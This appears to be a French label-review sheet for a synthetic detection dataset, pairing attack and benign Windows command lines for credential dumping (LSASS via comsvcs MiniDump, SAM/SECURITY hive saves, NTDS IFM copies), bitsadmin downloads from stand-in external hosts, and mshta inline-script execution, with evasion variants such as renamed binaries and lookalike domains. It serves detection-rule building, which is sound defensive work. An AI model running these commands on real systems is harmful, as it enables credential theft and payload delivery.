# Relecture des étiquettes : lot test3

Si une étiquette est fausse, corrigez le fichier dans `data/scenarios/` puis relancez `python -m sigmaforge.dataset`.

## T1003.001 : Copie de la mémoire de LSASS par comsvcs

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | synthetic | `rundll32.exe comsvcs.dll, MiniDump 1148 C:\Users\Public\Videos\v.bin full` | `C:\Windows\System32\cmd.exe` | `CORP\e.durand` | Copie de LSASS par comsvcs vers un dossier public. |
| ATTAQUE | synthetic | `"C:\Windows\system32\rundll32.exe" C:\Windows\system32\comsvcs.dll,MiniDump 540 C:\Windows\System32\spool\drivers\color\c.dat full` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_sbenali` | MiniDump vers un dossier systeme peu surveille, lance par PowerShell. |
| ATTAQUE | synthetic | `svchelp.exe C:\Windows\System32\comsvcs.dll,#24 912 C:\Windows\Temp\kb.tmp full` | `C:\Windows\System32\cmd.exe` | `CORP\r.amrani` | rundll32 copie sous le nom svchelp.exe, ordinal 24 de comsvcs. |
| ATTAQUE | synthetic | `C:\ProgramData\Contoso\upd.exe comsvcs.dll MiniDump 868 C:\ProgramData\Contoso\upd.log full` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ykhalil` | rundll32 renomme dans un dossier qui imite Contoso. |
| ATTAQUE | synthetic | `RunDll32.exe "C:\Windows\System32\COMSVCS.DLL",MiniDump 1260 "D:\Backup\lsa_1260.dmp" full` | `C:\Windows\System32\cmd.exe` | `CORP\svc_backup` | Compte de sauvegarde vole, sortie dans D:\Backup, mais memoire LSASS copiee. |
| ATTAQUE | synthetic | `rundll32.exe C:\Windows\System32\comsvcs.dll,#24 776 \\sauvegarde.corp.local.example.net\drop$\l.bin full` | `C:\Windows\System32\cmd.exe` | `CORP\adm_rlopez` | Sortie vers un partage externe dont le nom contient un mot interne. |
| ATTAQUE | synthetic | `rundll32.exe C:\Windows\System32\comsvcs.dll MiniDump 1316 C:\Windows\System32\LogFiles\WMI\w.etl full` | `C:\Windows\System32\wbem\WmiPrvSE.exe` | `NT AUTHORITY\SYSTEM` | Lance par WMI sous le compte systeme, fichier dans LogFiles. |
| ATTAQUE | synthetic | `"rundll32.exe" "comsvcs.dll",MiniDump 1004 "C:\Users\k.benjelloun\AppData\Local\CrashDumps\app_crash.dmp" full` | `C:\Windows\System32\wscript.exe` | `CORP\k.benjelloun` | Lance depuis wscript, fichier nomme comme un rapport de plantage. |
| ATTAQUE | synthetic | `rundll32.exe C:\Windows\System32\comsvcs.dll,MiniDump 692 C:\Windows\CCM\Logs\ccmlsa.log full` | `C:\Windows\CCM\CcmExec.exe` | `NT AUTHORITY\SYSTEM` | Parent de deploiement habituel, mais MiniDump vers un faux journal CCM. |
| ATTAQUE | synthetic | `RUNDLL32.EXE COMSVCS.DLL,#24 820 \\deploy01\apps\logs\r.tmp full` | `C:\Windows\System32\cmd.exe` | `CORP\svc_deploy` | Compte de deploiement vole, sortie sur le serveur interne de deploiement. |
| normal | synthetic | `rundll32.exe C:\Windows\System32\shell32.dll,Control_RunDLL main.cpl` | `C:\Windows\explorer.exe` | `CORP\m.tazi` | Ouverture du panneau souris par un employe. |
| normal | synthetic | `rundll32.exe shell32.dll,Control_RunDLL appwiz.cpl,,0` | `C:\Windows\explorer.exe` | `CORP\s.alami` | Ouverture de la liste des programmes installes. |
| normal | synthetic | `rundll32.exe C:\Windows\System32\url.dll,FileProtocolHandler \\srv-apps.corp.local\docs\guide.pdf` | `C:\Windows\explorer.exe` | `CORP\n.zahra` | Ouverture dun document sur un serveur interne de la fiche. |
| normal | synthetic | `rundll32.exe C:\Windows\System32\pnpclean.dll,RunDLL_PnpClean /DRIVERS /MAXCLEAN` | `C:\Windows\System32\cmd.exe` | `CORP\adm_kbennani` | Nettoyage de pilotes par un administrateur. |
| normal | synthetic | `rundll32.exe C:\Windows\System32\setupapi.dll,InstallHinfSection DefaultInstall 132 "C:\Program Files\Contoso\Support\drv.inf"` | `C:\Windows\System32\msiexec.exe` | `NT AUTHORITY\SYSTEM` | Installation dun pilote depuis un dossier Program Files. |
| normal | synthetic | `rundll32.exe C:\Windows\System32\mshtml.dll,PrintHTML "C:\Users\l.fassi\Documents\devis.html"` | `C:\Windows\explorer.exe` | `CORP\l.fassi` | Impression dune page HTML locale. |
| normal | synthetic | `rundll32.exe C:\Windows\System32\powrprof.dll,SetSuspendState 0,1,0` | `C:\Windows\explorer.exe` | `CORP\h.lamrani` | Mise en veille du poste. |
| normal | synthetic | `rundll32.exe C:\Windows\System32\shell32.dll,SHHelpShortcuts_RunDLL FontsFolder` | `C:\Windows\explorer.exe` | `CORP\i.chraibi` | Ouverture du dossier des polices. |
| normal | synthetic | `rundll32.exe cryptext.dll,CryptExtOpenCER C:\Users\helpdesk01\Desktop\corp-ca.cer` | `C:\Windows\explorer.exe` | `CORP\helpdesk01` | Le support ouvre un certificat sur son bureau. |
| normal | synthetic | `rundll32.exe "C:\Program Files\Contoso Backup\cbhelper.dll",RegisterSnapshotProvider` | `C:\Program Files\Contoso Backup\agent.exe` | `CORP\svc_backup` | Agent de sauvegarde de la fiche qui enregistre son module de cliche. |

## T1003.002 : Copie de la base SAM par reg.exe

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | synthetic | `reg.exe save HKLM\SAM C:\Users\Public\Pictures\p.hiv /y` | `C:\Windows\System32\cmd.exe` | `CORP\e.durand` | Sauvegarde de SAM dans un dossier public. |
| ATTAQUE | synthetic | `reg.exe SAVE "HKLM\SECURITY" "C:\Windows\System32\spool\drivers\color\sec.dat"` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_sbenali` | Ruche SECURITY copiee vers un dossier systeme, guillemets. |
| ATTAQUE | synthetic | `regsvc.exe save hklm\sam C:\Windows\Temp\rs.tmp /y` | `C:\Windows\System32\cmd.exe` | `CORP\r.amrani` | reg.exe copie sous le nom regsvc.exe. |
| ATTAQUE | synthetic | `C:\ProgramData\Contoso\cfg.exe export HKLM\SECURITY C:\ProgramData\Contoso\cfg.reg` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ykhalil` | reg.exe renomme dans un faux dossier Contoso, export de SECURITY. |
| ATTAQUE | synthetic | `reg.exe save HKLM\SAM \\sauvegarde.corp.local.example.net\in\sam.hiv /y` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ynouri` | Envoi de SAM vers un domaine externe contenant un nom interne. |
| ATTAQUE | synthetic | `REG SAVE HKLM\SECURITY C:\Windows\Temp\KB5034441.log /y` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_hamdi` | Fichier nomme comme une mise a jour, compte admin vole. |
| ATTAQUE | synthetic | `reg.exe save HKLM\SECURITY .\sec.tmp` | `C:\Windows\System32\wbem\WmiPrvSE.exe` | `NT AUTHORITY\SYSTEM` | Lance par WMI, chemin relatif. |
| ATTAQUE | synthetic | `reg  SAVE HKEY_LOCAL_MACHINE\SECURITY "C:\Users\i.chraibi\AppData\Local\Temp\s e.bin" /y` | `C:\Windows\System32\cmd.exe` | `CORP\i.chraibi` | Nom long de ruche avec espace et guillemets, dossier temporaire. |
| ATTAQUE | synthetic | `reg.exe save HKLM\SYSTEM C:\Windows\CCM\Logs\sysstate.log` | `C:\Windows\CCM\CcmExec.exe` | `NT AUTHORITY\SYSTEM` | Parent de deploiement habituel, ruche SYSTEM dans un faux journal CCM. |
| ATTAQUE | synthetic | `reg.exe SAVE HKLM\sam C:\Users\Public\Documents\desktop.ini.bak /y` | `C:\Windows\System32\wscript.exe` | `CORP\b.alaoui` | SAM cachee sous un faux nom desktop.ini.bak, lance par wscript. |
| normal | synthetic | `reg.exe query HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Uninstall /s /f Contoso` | `C:\Windows\System32\cmd.exe` | `CORP\adm_kbennani` | Recherche de logiciels installes par un administrateur. |
| normal | synthetic | `reg.exe save HKLM\SOFTWARE\Contoso\Agent D:\Backup\agent_cfg.hiv /y` | `C:\Program Files\Contoso Backup\agent.exe` | `CORP\svc_backup` | Sauvegarde dune cle logicielle dans D:\Backup par le compte de sauvegarde. |
| normal | synthetic | `reg.exe export HKCU\Software\Microsoft\Office\16.0\Outlook\Profiles C:\Users\n.zahra\Documents\outlook_profiles.reg /y` | `C:\Windows\System32\cmd.exe` | `CORP\n.zahra` | Export des profils Outlook de lutilisateur dans ses documents. |
| normal | synthetic | `reg.exe add "HKCU\Control Panel\Desktop" /v ScreenSaveTimeOut /t REG_SZ /d 600 /f` | `C:\Windows\System32\cmd.exe` | `CORP\m.tazi` | Script de connexion qui regle la veille de lecran. |
| normal | synthetic | `reg.exe delete HKLM\SOFTWARE\Contoso\Agent\Cache /f` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ykhalil` | Suppression dun cache logiciel par un administrateur. |
| normal | synthetic | `reg.exe load HKU\TempHive C:\Users\Default\NTUSER.DAT` | `C:\Windows\System32\cmd.exe` | `CORP\adm_rlopez` | Chargement du profil par defaut pour le modifier hors ligne. |
| normal | synthetic | `reg.exe copy HKLM\SOFTWARE\Fabrikam\Cfg HKLM\SOFTWARE\Fabrikam\CfgOld /s /f` | `C:\Windows\System32\cmd.exe` | `CORP\adm_hamdi` | Copie dune cle logicielle vers une cle darchive. |
| normal | synthetic | `reg.exe export HKLM\SYSTEM\CurrentControlSet\Services\Contoso\Parameters E:\Sauvegardes\params.reg /y` | `C:\Program Files\Contoso Backup\agent.exe` | `CORP\svc_backup` | Export de parametres de service vers E:\Sauvegardes par la sauvegarde. |
| normal | synthetic | `reg.exe query \\srv-apps.corp.local\HKLM\SOFTWARE\Contoso /v Version` | `C:\Windows\System32\cmd.exe` | `CORP\helpdesk02` | Le support interroge la version dun logiciel sur un serveur interne. |
| normal | synthetic | `C:\Windows\regedit.exe /e C:\Users\a.martin\Documents\prefs.reg "HKEY_CURRENT_USER\Software\Contoso"` | `C:\Windows\explorer.exe` | `CORP\a.martin` | Export des preferences dun logiciel avec regedit dans les documents. |

## T1003.003 : Copie de la base NTDS par ntdsutil

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | synthetic | `ntdsutil.exe "ac i ntds" "ifm" "create full C:\Users\Public\Music\m" quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\e.durand` | IFM vers un dossier public. |
| ATTAQUE | synthetic | `ntdsutil.exe "activate instance ntds" "ifm" "create sysvol full C:\Windows\System32\spool\drivers\color\i" quit quit` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_sbenali` | IFM avec SYSVOL dans un dossier systeme peu surveille. |
| ATTAQUE | synthetic | `dbtool.exe "ac i ntds" ifm "create full C:\ProgramData\dbt" q q` | `C:\Windows\System32\cmd.exe` | `CORP\r.amrani` | ntdsutil copie sous le nom dbtool.exe. |
| ATTAQUE | synthetic | `C:\ProgramData\Contoso\inv.exe "activate instance ntds" ifm "create full C:\ProgramData\Contoso\i" quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ykhalil` | ntdsutil renomme dans un faux dossier Contoso. |
| ATTAQUE | synthetic | `ntdsutil.exe "ac i ntds" "ifm" "create full \\sauvegarde.corp.local.example.net\ifm$\dc01" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_tbenali` | IFM envoye vers un domaine externe contenant un nom interne. |
| ATTAQUE | synthetic | `NTDSUTIL "AC I NTDS" "IFM" "CREATE FULL C:\Users\Public\Documents\IFM\DC-Paris" Q Q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_hamdi` | Nom de dossier DC-Paris imite, mais sous C:\Users\Public. |
| ATTAQUE | synthetic | `ntdsutil "ac i ntds" "ifm" "create full C:\inetpub\wwwroot\ifm" q q` | `C:\Windows\System32\wscript.exe` | `CORP\b.alaoui` | IFM place dans la racine du serveur web. |
| ATTAQUE | synthetic | `ntdsutil "ac i ntds" "ifm" "create sysvol rodc C:\Windows\Registration\r" q q` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\adm_rlopez` | IFM pour RODC dans un dossier systeme. |
| ATTAQUE | synthetic | `ntdsutil.exe "ac i ntds" "ifm" "cr fu C:\Windows\CCM\Logs\ifm" q q` | `C:\Windows\CCM\CcmExec.exe` | `NT AUTHORITY\SYSTEM` | Parent de deploiement habituel, IFM dans un faux dossier de journaux CCM. |
| ATTAQUE | synthetic | `ntdsutil "activate instance ntds" "ifm" "create full C:\Users\svc_deploy\AppData\Local\Temp\x" q q` | `C:\Windows\System32\cmd.exe` | `CORP\svc_deploy` | Compte de deploiement vole, IFM dans son dossier temporaire. |
| normal | synthetic | `ntdsutil "ac i ntds" "ifm" "create full D:\IFM\DC-Casa" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_kbennani` | Copie IFM dans D:\IFM pour preparer un nouveau controleur. |
| normal | synthetic | `ntdsutil.exe "activate instance ntds" ifm "create sysvol full E:\IFM\DC-Rabat" quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ykhalil` | Copie IFM avec SYSVOL dans E:\IFM. |
| normal | synthetic | `ntdsutil.exe "activate instance ntds" "semantic database analysis" "verbose on" "go" quit quit` | `C:\Windows\System32\cmd.exe` | `CORP\adm_rlopez` | Analyse semantique de la base, maintenance sans copie. |
| normal | synthetic | `ntdsutil.exe "activate instance ntds" "files" "info" "integrity" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_tbenali` | Info et integrite des fichiers de la base, sans copie. |
| normal | synthetic | `ntdsutil "metadata cleanup" "connections" "connect to server DC02" q "select operation target" "list sites" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_hamdi` | Nettoyage de metadonnees, liste des sites. |
| normal | synthetic | `ntdsutil "roles" "connections" "connect to server DC03.corp.local" q "transfer schema master" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_sbenali` | Transfert du role de maitre de schema. |
| normal | synthetic | `ntdsutil "domain management" "connections" "connect to server dc01" q "list" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ynouri` | Liste des domaines via la gestion de domaine. |
| normal | synthetic | `ntdsutil "ldap policies" "connections" "connect to server dc01" q "show values" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_kbennani` | Affichage des limites LDAP du controleur. |
| normal | synthetic | `ntdsutil.exe "ac i ntds" "ifm" "create sysvol rodc D:\IFM\RODC-Agadir" q q` | `C:\Windows\System32\cmd.exe` | `CORP\adm_hamdi` | Copie IFM pour RODC dans D:\IFM. |
| normal | synthetic | `repadmin.exe /replsummary` | `C:\Windows\System32\cmd.exe` | `CORP\adm_rlopez` | Resume de la replication entre controleurs, autre outil dadministration. |

## T1197 : Téléchargement par bitsadmin

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | synthetic | `bitsadmin /transfer dl /download /priority normal http://192.0.2.88/tools/pv.exe C:\Users\Public\Videos\pv.exe` | `C:\Windows\System32\cmd.exe` | `CORP\e.durand` | Telechargement dun executable depuis une adresse externe vers un dossier public. |
| ATTAQUE | synthetic | `bitsadmin.exe /addfile j2 https://dl.static-cdn.example.net/v/r.dll C:\ProgramData\Microsoft\Crypto\r.dll` | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` | `CORP\r.amrani` | Ajout dune DLL externe dans un dossier Crypto de ProgramData. |
| ATTAQUE | synthetic | `transfer.exe /transfer x /download /priority foreground https://198.51.100.60/b/h.dll C:\Users\Public\h.dll` | `C:\Windows\System32\cmd.exe` | `CORP\k.benjelloun` | bitsadmin copie sous le nom transfer.exe. |
| ATTAQUE | synthetic | `C:\ProgramData\Contoso\sync.exe /transfer sync /download http://updates.contoso.local.example.com/agent/cfg.exe C:\ProgramData\Contoso\cfg.exe` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ykhalil` | bitsadmin renomme dans un faux dossier Contoso, domaine externe imitant le fournisseur. |
| ATTAQUE | synthetic | `bitsadmin /transfer WUpatch /download /priority low https://download.microsoft.com.example.net/dl/KB5034442.exe C:\Windows\Temp\KB5034442.exe` | `C:\Windows\System32\cmd.exe` | `CORP\adm_sbenali` | Faux domaine Microsoft externe, faux correctif, compte admin vole. |
| ATTAQUE | synthetic | `BITSADMIN /TRANSFER j /DOWNLOAD /PRIORITY HIGH HTTPS://203.0.113.200:8443/a C:\Users\r.idrissi\AppData\Roaming\Microsoft\a.exe` | `C:\Windows\System32\cmd.exe` | `CORP\r.idrissi` | Majuscules, port inhabituel, executable dans le profil Roaming. |
| ATTAQUE | synthetic | `bitsadmin /rawreturn /transfer "Windows Update" /download /priority normal https://cdn-sync.example.org/w/k.bin "C:\Users\Public\Documents\k.bin"` | `C:\Windows\System32\wscript.exe` | `CORP\n.zahra` | Faux nom de tache Windows Update, option rawreturn, lance par wscript. |
| ATTAQUE | synthetic | `bitsadmin.exe /transfer d /download http://updates-corp.example/s/x.exe C:\Windows\Tasks\x.exe` | `C:\Windows\System32\mshta.exe` | `CORP\b.alaoui` | Telechargement dun executable dans C:\Windows\Tasks depuis un domaine externe. |
| ATTAQUE | synthetic | `bitsadmin /transfer pfix /download http://deploy.corp.local.example.org/pkg/printer_fix.exe C:\Windows\Temp\printer_fix.exe` | `C:\Windows\CCM\CcmExec.exe` | `NT AUTHORITY\SYSTEM` | Parent de deploiement habituel, mais domaine externe qui imite deploy.corp.local. |
| ATTAQUE | synthetic | `bitsadmin /transfer q2 /download /priority high https://198.51.100.9/img/logo.png C:\Users\Public\Pictures\logo.exe` | `C:\Windows\System32\cmd.exe` | `CORP\helpdesk03` | Compte support vole, fichier executable cache sous une extension image. |
| normal | synthetic | `bitsadmin /transfer fixes /download /priority normal https://download.microsoft.com/download/c/d/windows10.0-kb5033375.msu C:\Windows\Temp\kb5033375.msu` | `C:\Windows\System32\cmd.exe` | `CORP\adm_kbennani` | Correctif depuis download.microsoft.com, fournisseur autorise. |
| normal | synthetic | `bitsadmin /complete JobMaj2` | `C:\Windows\System32\cmd.exe` | `CORP\adm_hamdi` | Cloture dune tache BITS terminee. |
| normal | synthetic | `bitsadmin /transfer cfgsync /download /priority low https://updates.contoso.local/agent/policies.json "C:\ProgramData\Contoso Agent\policies.json"` | `C:\Windows\CCM\CcmExec.exe` | `NT AUTHORITY\SYSTEM` | Politiques de lagent depuis updates.contoso.local. |
| normal | synthetic | `bitsadmin /transfer offcfg /download \\deploy01\apps\office\config.xml C:\Windows\Temp\config.xml` | `C:\Windows\CCM\CcmExec.exe` | `CORP\svc_deploy` | Configuration Office copiee depuis le serveur de deploiement interne. |
| normal | synthetic | `bitsadmin /setpriority JobMaj2 low` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ykhalil` | Baisse de priorite dune tache par un administrateur. |
| normal | synthetic | `bitsadmin /transfer cfg2 /download http://intranet.corp.local/soft/outils.cab C:\ProgramData\Contoso\outils.cab` | `C:\Windows\System32\cmd.exe` | `CORP\adm_sbenali` | Outils internes telecharges depuis lintranet. |
| normal | synthetic | `bitsadmin /peers /list` | `C:\Windows\System32\cmd.exe` | `CORP\adm_rlopez` | Liste des pairs de cache BITS, diagnostic. |
| normal | synthetic | `bitsadmin /listfiles JobMaj2` | `C:\Windows\System32\cmd.exe` | `CORP\helpdesk01` | Liste des fichiers dune tache existante. |
| normal | synthetic | `bitsadmin /transfer storeapp /download /priority low https://dl.delivery.mp.microsoft.com/filestreamingservice/files/4a1f/pkg.appx C:\Windows\Temp\pkg.appx` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ynouri` | Paquet du Microsoft Store telecharge depuis un serveur Microsoft de distribution. |
| normal | synthetic | `powershell.exe -NoProfile -Command Get-BitsTransfer -AllUsers` | `C:\Windows\System32\cmd.exe` | `CORP\adm_tbenali` | Liste des transferts BITS avec PowerShell, autre outil de diagnostic. |

## T1218.005 : Exécution de script par mshta

| Étiquette | Source | Commande | Parent | Utilisateur | Pourquoi |
|---|---|---|---|---|---|
| ATTAQUE | synthetic | `mshta.exe vbscript:Execute("CreateObject(""WScript.Shell"").Run ""cmd /c certutil -urlcache -f http://198.51.100.40/a C:\Users\Public\a.exe"",0:close")` | `C:\Windows\System32\cmd.exe` | `CORP\e.durand` | VBScript en ligne qui telecharge un fichier avec certutil. |
| ATTAQUE | synthetic | `mshta https://203.0.113.150/doc/guide.hta` | `C:\Windows\explorer.exe` | `CORP\r.amrani` | Fichier HTA charge depuis une adresse externe. |
| ATTAQUE | synthetic | `htaview.exe C:\Users\k.rhazi\AppData\Local\Temp\notice.hta` | `C:\Windows\System32\cmd.exe` | `CORP\k.rhazi` | mshta copie sous le nom htaview.exe, HTA dans Temp. |
| ATTAQUE | synthetic | `C:\ProgramData\Contoso\helper.exe "javascript:new ActiveXObject('WScript.Shell').Run('cmd /c net user > C:\\ProgramData\\Contoso\\u.txt',0);close()"` | `C:\Windows\System32\cmd.exe` | `CORP\adm_ykhalil` | mshta renomme dans un faux dossier Contoso, JavaScript en ligne. |
| ATTAQUE | synthetic | `mshta.exe https://intranet.corp.local.example.net/portail/rh.hta` | `C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE` | `CORP\m.tazi` | Lien dans un courriel vers un domaine externe qui contient intranet.corp.local. |
| ATTAQUE | synthetic | `MSHTA.EXE "C:\Users\Public\Desktop\Support-Contoso.hta"` | `C:\Program Files\Microsoft Office\root\Office16\WINWORD.EXE` | `CORP\s.alami` | HTA dans le bureau public lance depuis Word. |
| ATTAQUE | synthetic | `mshta.exe vbscript:CreateObject("Wscript.Shell").Run("cmd /c start /min C:\Windows\Temp\z.bat",0)(window.close)` | `C:\Windows\System32\wscript.exe` | `CORP\b.alaoui` | VBScript en ligne qui lance un fichier batch dans Windows\Temp. |
| ATTAQUE | synthetic | `mshta.exe \\203.0.113.8\share\inv.hta` | `C:\Windows\explorer.exe` | `CORP\n.zahra` | HTA ouvert depuis un partage reseau externe par adresse IP. |
| ATTAQUE | synthetic | `MSHTA "about:<hta:application><script>moveTo(-4000,-4000);new ActiveXObject('Shell.Application').ShellExecute('cmd.exe','/c ver > C:\\Users\\Public\\v.txt','','open',0);close()</script>"` | `C:\Windows\System32\cmd.exe` | `CORP\adm_fzahraoui` | Page about avec script qui lance cmd cache, compte admin vole. |
| normal | synthetic | `mshta.exe "C:\Program Files\Contoso\Support\diag.hta" /silent` | `C:\Windows\explorer.exe` | `CORP\m.tazi` | Page de diagnostic dun logiciel installe, dans Program Files. |
| normal | synthetic | `"C:\Windows\System32\mshta.exe" "C:\Program Files (x86)\Fabrikam\Setup\bienvenue.hta"` | `C:\Windows\explorer.exe` | `CORP\s.alami` | Page de bienvenue dun logiciel dans Program Files (x86). |
| normal | synthetic | `mshta.exe "C:\Program Files\Common Files\Contoso\license.hta" /lang:fr` | `C:\Windows\explorer.exe` | `CORP\l.fassi` | Page de licence dans les fichiers communs de Program Files. |
| normal | synthetic | `mshta.exe "C:\Program Files (x86)\Epson\Utilitaire\assistant.hta"` | `C:\Windows\explorer.exe` | `CORP\i.chraibi` | Assistant dimprimante installe dans Program Files (x86). |
| normal | synthetic | `mshta.exe http://intranet.corp.local/rh/conges.hta` | `C:\Windows\explorer.exe` | `CORP\n.zahra` | Page de conges de lintranet interne. |
| normal | synthetic | `mshta.exe "C:\Program Files (x86)\Adobe\Reader\Setup\welcome.hta" /install` | `C:\Windows\System32\msiexec.exe` | `NT AUTHORITY\SYSTEM` | Installation dun lecteur PDF qui ouvre sa page HTA, lancee par msiexec. |
| normal | synthetic | `mshta.exe "C:\Program Files\Common Files\Autodesk Shared\licensing.hta" /check` | `C:\Program Files\Autodesk\AutoCAD\acad.exe` | `CORP\h.lamrani` | Verification de licence dun autre logiciel, dans Program Files. |
| normal | synthetic | `mshta.exe "C:\Program Files\Lenovo\Vantage\welcome.hta" /first-run` | `C:\Windows\explorer.exe` | `CORP\k.benjelloun` | Premier lancement dun utilitaire de portable, page dans Program Files. |
| normal | synthetic | `tasklist.exe /fi "imagename eq mshta.exe"` | `C:\Windows\System32\cmd.exe` | `CORP\helpdesk02` | Le support verifie si mshta tourne, simple liste de processus. |
| normal | synthetic | `taskkill.exe /im mshta.exe /f` | `C:\Windows\System32\cmd.exe` | `CORP\helpdesk01` | Le support ferme une page HTA bloquee. |
